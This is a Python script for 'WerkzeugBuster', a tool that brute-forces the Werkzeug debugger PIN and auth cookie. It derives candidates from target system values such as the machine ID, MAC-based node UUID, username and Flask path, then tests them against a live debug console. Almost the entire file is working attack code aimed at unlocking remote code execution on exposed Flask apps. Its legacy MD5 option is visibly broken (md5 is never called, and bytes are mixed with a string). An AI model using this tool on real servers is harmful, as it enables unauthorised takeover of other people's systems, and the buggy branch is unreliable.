#!/usr/bin/env python3

"""
WerkzeugBuster
A tool to generate and test Werkzeug debugger PIN and cookies. It automates the generation 
of possible PINs / cookies and can directly tests them against a live console endpoint.

Author: Steven Kurka (sk0x)
Repository: https://github.com/sk0x/WerkzeugBuster
License: MIT
Date: 25 Nov 2025
"""

import argparse
import hashlib
import itertools
import time
import csv
import sys
import requests

VERSION = "0.1"

def header() -> str:
    print(f"""
██╗    ██╗███████╗██████╗ ██╗  ██╗███████╗███████╗██╗   ██╗ ██████╗ 
██║    ██║██╔════╝██╔══██╗██║ ██╔╝╚══███╔╝██╔════╝██║   ██║██╔════╝ 
██║ █╗ ██║█████╗  ██████╔╝█████╔╝   ███╔╝ █████╗  ██║   ██║██║  ███╗
██║███╗██║██╔══╝  ██╔══██╗██╔═██╗  ███╔╝  ██╔══╝  ██║   ██║██║   ██║
╚███╔███╔╝███████╗██║  ██║██║  ██╗███████╗███████╗╚██████╔╝╚██████╔╝
 ╚══╝╚══╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══════╝ ╚═════╝  ╚═════╝ 
                                                                    
        ██████╗ ██╗   ██╗███████╗████████╗███████╗██████╗           
        ██╔══██╗██║   ██║██╔════╝╚══██╔══╝██╔════╝██╔══██╗          
        ██████╔╝██║   ██║███████╗   ██║   █████╗  ██████╔╝          
        ██╔══██╗██║   ██║╚════██║   ██║   ██╔══╝  ██╔══██╗          
        ██████╔╝╚██████╔╝███████║   ██║   ███████╗██║  ██║          
        ╚═════╝  ╚═════╝ ╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝          

v{VERSION}
{"_"*68}

    """)

def hash_pin(pin: str) -> str:
    return hashlib.sha1(f"{pin} added salt".encode("utf-8", "replace")).hexdigest()[:12]

def hash_pin_old(pin: str) -> str:
    return hashlib.md5(pin + b"shittysalt").hexdigest()[:12]

def to_uuid(hexvalue: str):
    cleaned = hexvalue.replace(":", "").replace(" ", "")
    try:
        return str(int(cleaned, 16))
    except ValueError:
        raise ValueError("Invalid HEX value provided")

def compute_pin(username, modname, appname, flaskpath, nodeuuid, machineid, use_old):
    h = hashlib.md5 if use_old else hashlib.sha1()
    
    converted_uuid = to_uuid(nodeuuid) if ":" in nodeuuid else nodeuuid
        
    public_bits = [username, modname, appname, flaskpath]
    private_bits = [converted_uuid, machineid]

    for bit in itertools.chain(public_bits, private_bits):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode("utf-8")
        h.update(bit)
    h.update(b"cookiesalt")

    cookie_name = "__wzd" + h.hexdigest()[:20]

    num = None
    if num is None:
        h.update(b'pinsalt')
        num = ('%09d' % int(h.hexdigest(), 16))[:9]

    rv = None
    if rv is None:
        for group_size in 5, 4, 3:
            if len(num) % group_size == 0:
                rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                            for x in range(0, len(num), group_size))
                break
    else:
        rv = num

    cookie_value = f"{int(time.time())}|{hash_pin_old(rv) if use_old else hash_pin(rv)}"

    return rv, cookie_name, cookie_value

def test_cookie(url, rows, custom_headers=None, proxy=None):
    for row in rows:
        pin, cookie_name, cookie_value = row[6], row[7], row[8]
        headers = {"Cookie": f"{cookie_name}={cookie_value}"}

        if custom_headers:
            headers.update(custom_headers)

        proxies = {"http": proxy, "https": proxy} if proxy else None

        response = requests.get(url, headers=headers, proxies=proxies)

        if response.status_code != 200:
            print("Status Code != 200. Check your URL.")
            return
        
        if 'EVALEX_TRUSTED = true' in response.text:
            print("* Valid PIN/Cookie found!")
            print("PIN\t\tCookie\t\t\t\tCookie Value")
            print(f"{pin}\t{cookie_name}\t{cookie_value}")
            return
    print("No valid PIN/Cookie found.")

def parse_headers(header_list):
    headers = {}
    if not header_list:
        return headers
    for h in header_list:
        if ":" not in h:
            raise ValueError(f"Invalid header format: {h}")
        key, value = h.split(":", 1)
        headers[key.strip()] = value.strip()
    return headers

def main():
    header()

    parser = argparse.ArgumentParser(description="WerkzeugBuster")

    parser.add_argument("--old", action="store_true", help="Use outdated MD5 and salt")
    parser.add_argument("--modall", action="store_true", help="Try all known modname values")
    parser.add_argument("--appall", action="store_true", help="Try all known appname values")

    parser.add_argument("-u", "--username", help="Comma separated usernames e.g. -u root,www-data")
    parser.add_argument("-p", "--path", help="Comma separated flask paths")
    parser.add_argument("-n", "--nodeuuid", help="Comma separated node uuids e.g. -n '00:0c:29:6f:c1:dc' or -n 52234797532")
    parser.add_argument("-m", "--machineid", help="Comma separated machine ids")

    parser.add_argument("--url", help="Werkzeug console URL to test generated cookie against")
    parser.add_argument("-H", "--header", action="append", help="Add custom HTTP headers e.g. -H 'User-Agent: Mozilla'")
    parser.add_argument("-x", "--proxy", help="HTTP proxy e.g. -x http://127.0.0.1:8080")

    parser.add_argument("-o", "--outputfile", help="CSV output file")
    parser.add_argument("-v", action="store_true", help="Verbose output")

    args = parser.parse_args()

    missing = []
    if not args.username:
        missing.append("--username")
    if not args.path:
        missing.append("--path")
    if not args.nodeuuid:
        missing.append("--nodeuuid")
    if not args.machineid:
        missing.append("--machineid")

    if missing:
        print("Missing required parameters:", ", ".join(missing))
        sys.exit(1)

    usernames = args.username.split(",")
    paths = args.path.split(",")
    nodeuuids = args.nodeuuid.split(",")
    machineids = args.machineid.split(",")

    modnames = ["flask.app"]
    if args.modall:
        modnames = ["flask.app", "werkzeug.debug"]

    appnames = ["Flask"]
    if args.appall:
        appnames = ["wsgi_app", "DebuggedApplication", "Flask"]

    combinations = itertools.product(usernames, modnames, appnames, paths, nodeuuids, machineids)

    rows = []
    for username, modname, appname, path, nodeuuid, machineid in combinations:
        pin, cookie_name, cookie_value = compute_pin(username, modname, appname, path, nodeuuid, machineid, args.old)
        rows.append([username, modname, appname, path, nodeuuid, machineid, pin, cookie_name, cookie_value])

    headers = ["username", "modname", "appname", "path", "nodeuuid", "machineid", "pin", "cookie", "cookievalue"]

    if args.outputfile:
        with open(args.outputfile, "w", newline="") as f:
            writer = csv.writer(f)
            writer.writerow(headers)
            writer.writerows(rows)
    else:
        print(",".join(headers)) if args.v else print("PIN\t\tCookie\t\t\t\tCookie Value")
        for row in rows:
            pin, cookie_name, cookie_value = row[6], row[7], row[8]
            print(",".join(row)) if args.v else print(f"{pin}\t{cookie_name}\t{cookie_value}")
            
    print()

    custom_headers = parse_headers(args.header)
    proxy = args.proxy

    if args.url: test_cookie(args.url, rows, custom_headers, proxy)


if __name__ == "__main__":
    main()
